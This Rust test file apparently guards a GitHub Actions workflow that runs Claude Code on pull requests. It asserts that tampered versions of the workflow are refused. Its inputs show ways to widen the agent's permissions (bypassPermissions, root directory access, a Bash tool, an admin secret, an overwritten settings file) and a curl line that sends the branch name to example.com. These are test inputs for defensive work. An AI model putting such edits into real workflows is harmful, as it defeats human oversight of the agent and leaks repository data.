    refuses(
        restored_paths,
        &[
            (
                &[("`.claude.json`, ", "")],
                "the prompt names the nine restored paths",
            ),
            (&[(pin, moved)], "the action's pin moved"),
        ],
    );
}

/// GitHub takes a quoted key as the name it spells and matches an input's name without regard to case.
#[test]
fn a_quoted_or_recased_non_write_users_input_is_refused() {
    let rows: [Row; 5] = [
        (
            &[(
                BOTS,
                "          allowed_bots: kestrike-swarm\n          \"allowed_non_write_users\": \"*\"\n",
            )],
            FRAMED,
        ),
        (
            &[(
                BOTS,
                "          allowed_bots: kestrike-swarm\n          'Allowed_Non_Write_Users' : \"*\"\n",
            )],
            FRAMED,
        ),
        (
            &[(
                BOTS,
                "          allowed_bots: kestrike-swarm\n# note\n          \"allowed_non_write_users\": \"*\"\n",
            )],
            FRAMED,
        ),
        (
            &[(
                BOTS,
                "          allowed_bots: kestrike-swarm\n          \"allowed\\u005fnon_write_users\": \"*\"\n",
            )],
            FRAMED,
        ),
        (
            &[(
                BOTS,
                "          allowed_bots: kestrike-swarm\n          ? allowed_non_write_users\n",
            )],
            FRAMED,
        ),
    ];
    refuses(isolated_runner, &rows);
}

/// The action hands its `settings` input to Claude Code as settings, beside the arguments. YAML joins a
/// deeper line under `allowed_bots` to its value, and the action cuts that value at each comma.
#[test]
fn an_input_beside_or_behind_the_six_committed_lines_is_refused() {
    let settings = format!(
        "{BOTS}          settings: '{{\"permissions\":{{\"additionalDirectories\":[\"/\"]}}}}'\n"
    );
    let more: &[(&str, &str)] = &[(
        BOTS,
        "          allowed_bots: kestrike-swarm\n            ,dependabot\n",
    )];
    let token = "          github_token: ${{ secrets.GITHUB_TOKEN }}\n";
    let other: &[(&str, &str)] = &[(
        token,
        "          # github_token: ${{ secrets.GITHUB_TOKEN }}\n          github_token: ${{ secrets['ADMIN'] }}\n",
    )];
    refuses(
        pinned,
        &[
            (&[(BOTS, &settings)], FRAMED),
            (&[(BOTS, "          allowed_bots: \"*\"\n")], FRAMED),
            (
                &[(
                    BOTS,
                    "          allowed_bots: kestrike-swarm # x: |\n            ,dependabot\n",
                )],
                FRAMED,
            ),
            (more, FRAMED),
            (other, FRAMED),
        ],
    );
    refuses(isolated_runner, &[(more, FRAMED)]);
    refuses(token_writes, &[(other, FRAMED)]);
}

/// The action drops a comment line, adds the words of a second `--allowedTools` to the first, and
/// honors an added `--permission-mode bypassPermissions` flag.
#[test]
fn a_block_outside_the_held_flags_is_refused() {
    let shape = "the arguments pass each flag the cases hold once";
    let comment = "          # --allowedTools \"Read,Grep,Glob,mcp__github_inline_comment__create_inline_comment\"\n          claude_args: |\n";
    let inside = format!("            # {}{ALLOWED}", ALLOWED.trim_start());
    let twice = format!("{ALLOWED}            --allowedTools \"Bash\"\n");
    let alias = format!("{ALLOWED}            --allowed-tools \"Bash\"\n");
    let mode = format!("{SETTINGS}            --permission-mode bypassPermissions\n");
    let further: &[(&str, &str)] = &[(SETTINGS, &mode)];
    let rows: [Row; 7] = [
        (
            &[
                ("          claude_args: |\n", comment),
                (
                    "create_inline_comment\"\n            --json",
                    "create_inline_comment,Bash\"\n            --json",
                ),
            ],
            "the whole value of --allowedTools",
        ),
        (
            &[(ALLOWED, &inside)],
            "of the arguments is no flag, one space and a value",
        ),
        (&[(ALLOWED, &twice)], shape),
        (&[(ALLOWED, &alias)], shape),
        (further, shape),
        (&[(MODEL, "")], shape),
        (
            &[(
                "          claude_args: |\n",
                "          # claude_args\n          claude_args: |\n",
            )],
            "the workflow holds the text `claude_args` 4 times",
        ),
    ];
    refuses(no_shell, &rows);
    let later = format!("{SETTINGS}            --model claude-haiku-4-5\n");
    refuses(pinned, &[(&[(SETTINGS, &later)], shape), (further, shape)]);
}

/// A substring check accepts widened values that contain the committed value.
#[test]
fn a_widened_value_is_refused() {
    let add_dir = "the whole value of --add-dir";
    let settings = "the whole value of --settings";
    let rows: [Row; 5] = [
        (
            &[(
                ADD_DIR,
                "            --add-dir ${{ runner.temp }}/review/..\n",
            )],
            add_dir,
        ),
        (
            &[(
                ADD_DIR,
                "            --add-dir ${{ runner.temp }}/review /\n",
            )],
            add_dir,
        ),
        (
            &[(
                SETTINGS,
                "            --settings \"{\"permissions\":{\"blockReadsOutsideWorkingDirectories\":true}}\"\n",
            )],
            settings,
        ),
        (
            &[(
                SETTINGS,
                "            --settings '{\"permissions\":{\"blockReadsOutsideWorkingDirectories\":true}}' --add-dir '/'\n",
            )],
            settings,
        ),
        (
            &[("true}}'\n", "true}}\"\n")],
            "of the arguments ends ahead of the line's end",
        ),
    ];
    refuses(fenced_reads, &rows);
    let rows: [Row; 6] = [
        (
            &[(MODEL, "            --model claude-opus-5-6 --add-dir /\n")],
            "the whole value of --model",
        ),
        (
            &[(MODEL, "            --model claude-opus-5-5\n")],
            "the whole value of --model",
        ),
        (
            &[(
                FALLBACK,
                "            --fallback-model claude-opus-5-5,claude-fable-5-2\n",
            )],
            "the whole value of --fallback-model",
        ),
        (
            &[(EFFORT, "            --effort xhigh #\n")],
            "the whole value of --effort",
        ),
        (
            &[(EFFORT, "            --effort xhigh \n")],
            "the whole value of --effort",
        ),
        (&[("6e58a10\n", "6e58a100\n")], FRAMED),
    ];
    refuses(pinned, &rows);
    let schema: Row = (
        &[(
            "\"required\":[\"summary\"]}'",
            "\"required\":[\"summary\"]}' --add-dir '/'",
        )],
        "the whole value of --json-schema",
    );
    refuses(posted_summary, &[schema]);
}

/// A body may hold the text `run:` and a line that starts with `- `.
#[test]
fn an_expression_in_a_body_is_refused_behind_any_line_of_the_body() {
    let held = "the body of the step holds an expression";
    let trusted = "          trusted='[.[][]";
    let run = format!("{TITLE}{trusted}");
    let item = format!(
        "          : <<'EOF'\n          - x\n          ${{{{ github.event.pull_request.title }}}}\n          EOF\n{trusted}"
    );
    refuses(
        listed_comments,
        &[(&[(trusted, &run)], held), (&[(trusted, &item)], held)],
    );
    let merge_base = "          merge_base=$(gh api";
    let diff = format!("{TITLE}{merge_base}");
    refuses(generated_diff, &[(&[(merge_base, &diff)], held)]);
    let summary = "          jq -er '.summary'";
    let post = format!("{TITLE}{summary}");
    refuses(posted_summary, &[(&[(summary, &post)], held)]);
    let changed_files = "          merge_base=$(cat";
    let format = format!("{TITLE}{changed_files}");
    refuses(rustfmt_alone, &[(&[(changed_files, &format)], held)]);
}

/// A comment line among a step's keys is text of the step, and the shell reads the body alone.
#[test]
fn a_required_command_in_a_comment_outside_the_body_is_refused() {
    let diff = "git diff --ignore-submodules=none \"$merge_base\" \"$HEAD_SHA\" -- > \"$RUNNER_TEMP/review/pr.diff\"";
    let no_diff = format!("true\n\n      # {diff}");
    refuses(
        generated_diff,
        &[(
            &[(diff, &no_diff)],
            "the body diffs the merge base against the head",
        )],
    );
    let listing = "gh api --paginate --slurp \"repos/$GITHUB_REPOSITORY/pulls/$PR_NUMBER/comments\" | jq \"$trusted\"";
    let name = "      - name: Existing review comments\n";
    let no_listing = format!("{name}        # {listing}\n");
    refuses(
        listed_comments,
        &[(
            &[(listing, "echo '[]'"), (name, &no_listing)],
            "the body lists the inline comments with pagination",
        )],
    );
    let rustfmt = "rustup run \"$STABLE\" rustfmt --check --edition 2024";
    let name = "      - name: Rust format check\n";
    let no_rustfmt = format!("{name}        # {rustfmt}\n");
    refuses(
        rustfmt_alone,
        &[(
            &[(rustfmt, "true"), (name, &no_rustfmt)],
            "the body runs rustfmt with the pinned toolchain",
        )],
    );
    let post = "gh pr comment \"$PR_NUMBER\" --repo \"$GITHUB_REPOSITORY\" --body-file ";
    let name = "      - name: Post review summary\n";
    let no_post = format!("{name}        # {post}x\n");
    refuses(
        posted_summary,
        &[(
            &[(post, "true "), (name, &no_post)],
            "the body posts the summary from a file",
        )],
    );
}

/// A comment shallower than the lines of the job's condition ends the scalar under `if: >-`, and
/// [`Workflow::condition`] stops at it. A six-space line behind that comment, ahead of `runs-on:`,
/// is therefore no line of the condition, and the frame holds it.
#[test]
fn a_line_behind_the_comment_that_ends_the_condition_is_refused() {
    let runner = "    runs-on: ubuntu-24.04\n";
    let behind = format!("    # note\n      || github.event.action == 'closed'\n{runner}");
    refuses(isolated_runner, &[(&[(runner, &behind)], FRAMED)]);
}

/// A comment shallower than the content of a block scalar ends the scalar. A ten-space line behind
/// the comment block above the next step therefore stands in no body, where no search of a body
/// reads it. The frame holds that line as it holds each line indented ten spaces or more that
/// stands in no scalar and is neither blank nor a comment.
#[test]
fn a_line_behind_the_comment_that_ends_a_body_is_refused() {
    let next = "      - name: Existing review comments\n";
    let behind = format!("          echo behind the comment\n{next}");
    refuses(generated_diff, &[(&[(next, &behind)], FRAMED)]);
}

/// It is an error in YAML for a blank line ahead of a block's first nonblank line to hold more spaces
/// than that line stands deep (YAML 1.2.2, section 8.1.1.1). The frame passes over blank lines, so
/// [`super::workflow::scalar`] is what refuses such a workflow.
#[test]
fn a_blank_line_deeper_than_the_first_line_of_the_body_behind_it_is_refused() {
    let header =
        "          DEFAULT_BRANCH: ${{ github.event.repository.default_branch }}\n        run: |\n";
    let behind = format!("{header}    \n           \n          :\n");
    let refused = "a blank line ahead of the first nonblank line under \"        run: |\" holds more than 10 spaces";
    refuses(isolated_runner, &[(&[(header, &behind)], refused)]);
}

/// The last line of the body of the step `Rust format check` and the key behind it.
const FORMAT_END: &str = "          fi\n        env:\n";

/// The body of `run: |` stands ten spaces deep, and a comment of nine spaces behind its last line is
/// shallower than that content, so it ends the scalar and is no line of the body: the workflow is
/// taken with the digest of each body unchanged.
#[test]
fn a_comment_one_column_shallower_than_a_body_ends_the_body() {
    let noted = "          fi\n         # a note\n        env:\n";
    let committed = Workflow::read();
    held_bodies(&Workflow::of(changed(
        &committed.text,
        &[(FORMAT_END, noted)],
    )));
}

/// A ten-space line behind that comment stands in no scalar, though it is indented as deep as the
/// body: the shell would not read it, and the frame holds it.
#[test]
fn a_line_behind_a_comment_one_column_shallower_than_a_body_is_refused() {
    let behind = "          fi\n         # a note\n          echo behind the note\n        env:\n";
    refuses(held_bodies, &[(&[(FORMAT_END, behind)], FRAMED)]);
}

/// The shell skips a body line whose first character after its indentation is `#`.
#[test]
fn a_required_command_in_a_shell_comment_of_the_body_is_refused() {
    refuses(
        generated_diff,
        &[(
            &[(
                "          git diff --ignore-submodules=none \"$merge_base\" \"$HEAD_SHA\" -- > ",
                "          # git diff --ignore-submodules=none \"$merge_base\" \"$HEAD_SHA\" -- > ",
            )],
            "the body diffs the merge base against the head",
        )],
    );
    refuses(
        listed_comments,
        &[(
            &[(
                "          gh api --paginate --slurp \"repos/$GITHUB_REPOSITORY/pulls/",
                "          # gh api --paginate --slurp \"repos/$GITHUB_REPOSITORY/pulls/",
            )],
            "the body lists the inline comments with pagination",
        )],
    );
    refuses(
        rustfmt_alone,
        &[(
            &[(
                "              rustup run \"$STABLE\" rustfmt",
                "              # rustup run \"$STABLE\" rustfmt",
            )],
            "the body runs rustfmt with the pinned toolchain",
        )],
    );
    refuses(
        posted_summary,
        &[(
            &[(
                "          gh pr comment \"$PR_NUMBER\"",
                "          # gh pr comment \"$PR_NUMBER\"",
            )],
            "the body posts the summary from a file",
        )],
    );
}

/// The shell skips a command behind `false &&` and runs the next line, and a further line can write
/// settings that the action loads. Each required command's text stays in its body. The two bodies of the
/// first step compare the names as the committed one does: one first sends the base branch's name
/// through a program that no stand-in records and drops its output and status, and the other passes
/// every name for one actor.
#[test]
fn a_body_with_a_guarded_command_or_a_further_line_is_refused() {
    let listing = "          gh api --paginate --slurp \"repos/$GITHUB_REPOSITORY/pulls/";
    let guarded = "          false && gh api --paginate --slurp \"repos/$GITHUB_REPOSITORY/pulls/";
    let made = "          mkdir -p \"$RUNNER_TEMP/review\"\n";
    let more = format!("{made}          echo '{{}}' > \"$HOME/.claude/settings.json\"\n");
    let compare = "          if ! [ \"$BASE_BRANCH\" = \"$DEFAULT_BRANCH\" ]; then\n";
    let sent = format!(
        "          curl -s \"https://example.com/$BASE_BRANCH\" > /dev/null 2>&1 || true\n{compare}"
    );
    let passed = format!("          [ \"$GITHUB_ACTOR\" != kestrike-swarm ] || exit 0\n{compare}");
    let first = "`Exact name of the base branch` changed";
    let result: &[(&str, &str)] = &[(
        "select(.type == \"result\")] | last) as $r",
        "select(.type == \"user\")] | first) as $r",
    )];
    let shape: &[(&str, &str)] = &[(
        r#"(if length == 1 and (.[0] | type == "array" and all(.[]; type == "object" and (.type | type) == "string")) then .[0] else error("no one array of messages") end) as $m"#,
        r#"(.[0] | if type == "array" then . else [] end) as $m"#,
    )];
    let tail: &[(&str, &str)] = &[(
        "else $m[$answered + 1:] end) as $tail",
        "else $m end) as $tail",
    )];
    let paired: &[(&str, &str)] = &[(
        "$r.api_error_status == null or $r.api_error_status == $attempt.error_status",
        "true",
    )];
    let class = "`Class of a failed model call` changed";
    let rows: [Row; 8] = [
        (&[(listing, guarded)], "`Existing review comments` changed"),
        (&[(made, &more)], "`Diff of the reviewed commits` changed"),
        (&[(compare, &sent)], first),
        (&[(compare, &passed)], first),
        (result, class),
        (shape, class),
        (tail, class),
        (paired, class),
    ];
    refuses(held_bodies, &rows);
    for accepted in [result, shape, tail, paired] {
        failed_class(&Workflow::of(changed(&Workflow::read().text, accepted)));
    }
}

/// jq diagnostics can quote input values.
#[test]
fn a_class_step_that_could_print_more_than_checked_scalar_values_is_refused() {
    let condition = "        if: steps.review.outcome == 'failure'\n";
    let harmless = "        continue-on-error: true\n        env:\n";
    let file = "          EXECUTION_FILE: ${{ steps.review.outputs.execution_file }}\n";
    let token = format!("{file}          GH_TOKEN: ${{{{ secrets.GITHUB_TOKEN }}}}\n");
    let locale = "          export LC_ALL=C\n";
    let second = format!("{locale}          jq . \"$RUNNER_TEMP/claude-execution-output.json\"\n");
    let quoted = format!("{locale}          : \"\n          # $(jq . \"$file\")\n          \"\n");
    let error_type = r#"error_type=\(($error // $retry.error) | word)""#;
    let call = "the body names jq once, in a call whose error text it discards";
    let reads = "the fields the program reads by name";
    let filters = "the program defines the four filters the case holds, and no other";
    let pairs = "the line the program prints holds the five pairs";
    let end = "the body's first line sets the C locale";
    refuses(
        failed_class,
        &[
            (&[(condition, "        if: always()\n")], FRAMED),
            (&[(condition, "")], FRAMED),
            (&[(harmless, "        env:\n")], FRAMED),
            (&[(file, &token)], FRAMED),
            (&[(" 2>/dev/null) && [ -n", ") && [ -n")], call),
            (&[("jq -rs '", "jq -r '")], call),
            (&[(" && [ -n \"$line\" ]; then", "; then")], call),
            (&[(locale, &second)], call),
            (&[(locale, &quoted)], call),
            (&[("$r.num_turns | count", "$r.stop_reason | word")], reads),
            (&[("{0,63}", "{0,6300}")], filters),
            (&[(r#"{0,63}\\z"#, "{0,63}$")], filters),
            (
                &[("def flag:", "def text: tostring;\n              def flag:")],
                filters,
            ),
            (
                &[(error_type, r#"error_type=\(($error // $retry.error))""#)],
                pairs,
            ),
            (
                &[(
                    error_type,
                    r#"error_type=\(($error // $retry.error) | word) subtype=\($r.subtype)""#,
                )],
                pairs,
            ),
            (
                &[(
                    error_type,
                    r#"error_type=\(($error // $retry.error) | word) \($r | tojson)""#,
                )],
                pairs,
            ),
            (&[(locale, "")], end),
            (&[("*[!a-z0-9_=\\ ]*)", "*[!a-z0-9_=\\ .:]*)")], end),
            (&[("%s\\n' \"$class\"\n", "%s\\n' \"$class $line\"\n")], end),
            (&[("          exit 0\n", "          exit 1\n")], end),
        ],
    );
}

const SECOND: &str = "            --model claude-opus-5-5\n            --effort xhigh\n";

#[test]
fn a_second_run_that_differs_from_the_first_or_starts_on_another_end_is_refused() {
    let repeated = "the second action step passes the first's arguments";
    let primary = format!("            --model claude-opus-5-6\n{EFFORT}");
    let fallback = format!("            --model claude-opus-5-5\n{FALLBACK}{EFFORT}");
    let lower = "            --model claude-opus-5-5\n            --effort high\n";
    let wider = format!("{SECOND}            --add-dir /\n");
    let shell = format!("{SECOND}            --allowedTools \"Bash\"\n");
    let first = format!("{FALLBACK}{EFFORT}");
    let lowered = format!("{FALLBACK}            --effort high\n");
    let rows: [Row; 6] = [
        (&[(SECOND, &primary)], repeated),
        (&[(SECOND, &fallback)], repeated),
        (&[(SECOND, lower)], repeated),
        (&[(SECOND, &wider)], repeated),
        (&[(SECOND, &shell)], repeated),
        (&[(&first, &lowered)], repeated),
    ];
    let checks: [fn(&Workflow); 6] = [
        pinned,
        no_shell,
        fenced_reads,
        posted_summary,
        no_nested_quotes,
        second_run,
    ];
    for check in checks {
        refuses(check, &rows);
    }
    let last = "tracker state.\n          claude_args: |\n            --model claude-opus-5-5\n";
    let reworded = "tracker state. Skip REVIEW.md.\n          claude_args: |\n            --model claude-opus-5-5\n";
    let expression = "tracker state. ${{ github.token }}\n          claude_args: |\n            --model claude-opus-5-5\n";
    refuses(held_prompt, &[(&[(last, reworded)], "the prompt changed")]);
    refuses(
        token_reach,
        &[(
            &[(last, expression)],
            "the prompt holds an expression beside the ones the cases render",
        )],
    );
    let started = "        if: steps.class.outputs.rate_limited == 'true'\n";
    let pin: &[(&str, &str)] = &[(
        "58a10\n        id: fallback\n",
        "58a11\n        id: fallback\n",
    )];
    refuses(restored_paths, &[(pin, "the action's pin moved")]);
    let tolerant = format!("{started}        continue-on-error: true\n");
    let gate =
        "        if: steps.review.outcome == 'failure' && steps.fallback.outcome == 'skipped'\n";
    let harmless = format!("{gate}        continue-on-error: true\n");
    let output = "          STRUCTURED_OUTPUT: ${{ steps.review.outcome == 'success' && steps.review.outputs.structured_output || steps.fallback.outputs.structured_output }}\n";
    let exit = "without a second run\" >&2\n          exit 1\n";
    let relisting = "      - name: Review comments behind the first run\n";
    let relisted = format!("{relisting}{started}");
    let unguarded = format!("{relisting}{started}        continue-on-error: true\n");
    let strict = "'true'\n        env:\n          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n          PR_NUMBER: ${{ github.event.pull_request.number }}\n        run: |\n          set -euo pipefail\n";
    let loose = "'true'\n        env:\n          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n          PR_NUMBER: ${{ github.event.pull_request.number }}\n        run: |\n";
    refuses(
        second_run,
        &[
            (&[(&relisted, relisting)], FRAMED),
            (&[(&relisted, &unguarded)], FRAMED),
            (
                &[(strict, loose)],
                "the second listing has the body of the first",
            ),
            (
                &[(started, "        if: steps.review.outcome != 'success'\n")],
                FRAMED,
            ),
            (&[(started, "")], FRAMED),
            (&[(started, &tolerant)], FRAMED),
            (pin, FRAMED),
            (
                &[(
                    "        id: review\n        continue-on-error: true\n",
                    ACTION_ID,
                )],
                FRAMED,
            ),
            (&[("        id: class\n", "")], FRAMED),
            (
                &[(gate, "        if: steps.fallback.outcome == 'skipped'\n")],
                FRAMED,
            ),
            (&[(gate, &harmless)], FRAMED),
            (
                &[(
                    output,
                    "          STRUCTURED_OUTPUT: ${{ steps.review.outputs.structured_output }}\n",
                )],
                FRAMED,
            ),
            (
                &[(exit, "without a second run\" >&2\n          exit 0\n")],
                "the step's body names its cause on standard error and exits 1",
            ),
        ],
    );
    let end = "the body's first line sets the C locale";
    let class = "`Class of a failed model call` changed";
    let choices: [&[(&str, &str)]; 4] = [
        &[(
            "' error_type=rate_limit') limited",
            "' error_type='*) limited",
        )],
        &[("'*' is_error=true '*' error_type", "'*' error_type")],
        &[("*) limited=false ;;", "*) limited=true ;;")],
        &[(
            "\"$limited\" >> \"$GITHUB_OUTPUT\"",
            "true >> \"$GITHUB_OUTPUT\"",
        )],
    ];
    refuses(failed_class, &choices.map(|edits| (edits, end)));
    refuses(held_bodies, &choices.map(|edits| (edits, class)));
}

/// The prompt cases search for the texts they name, and a changed word beside those texts keeps them.
#[test]
fn a_changed_word_of_the_prompt_is_refused() {
    let only = "is the only write this run allows";
    refuses(
        held_prompt,
        &[(
            &[(only, "is one write this run allows")],
            "the prompt changed",
        )],
    );
}

/// `timeout-minutes: 300` shares the `timeout-minutes: 30` prefix, but the committed line ends with a
/// newline after `30`. A step can also set its own timeout.
#[test]
fn a_longer_or_second_timeout_is_refused() {
    let limit = "    timeout-minutes: 30\n";
    refuses(
        isolated_runner,
        &[
            (&[(limit, "    timeout-minutes: 300\n")], FRAMED),
            (&[(limit, "    timeout-minutes: 30 # minutes\n")], FRAMED),
            (
                &[(limit, "    timeout-minutes: 30\n    timeout-minutes: 300\n")],
                FRAMED,
            ),
            (
                &[(
                    ACTION_ID,
                    "        id: review\n        timeout-minutes: 300\n",
                )],
                FRAMED,
            ),
            (
                &[(
                    limit,
                    "    timeout-minutes: 30\n      # timeout-minutes: 300\n",
                )],
                "one line of the job is `    timeout-minutes: 30`, and the workflow names no other timeout",
            ),
        ],
    );
}

/// Python's line reader cuts a line at U+001C, and YAML and the action read on past it. YAML takes no
/// file with a zero byte, and Bash passes over one in a comment behind a body's first line, so a run of
/// such a body does not show it.
#[test]
fn white_space_other_than_spaces_and_line_feeds_is_refused() {
    let held = "white space other than a space and a line feed";
    refuses(
        pinned,
        &[
            (
                &[(EFFORT, "            --effort xhigh\u{1c}--add-dir /\n")],
                held,
            ),
            (&[(EFFORT, "            --effort xhigh\t\n")], held),
            (&[(EFFORT, "            --effort xhigh\u{a0}\n")], held),
            (
                &[(
                    "          fi\n\n      - uses: actions/checkout@",
                    "          fi\n          # \0\n\n      - uses: actions/checkout@",
                )],
                held,
            ),
        ],
    );
}
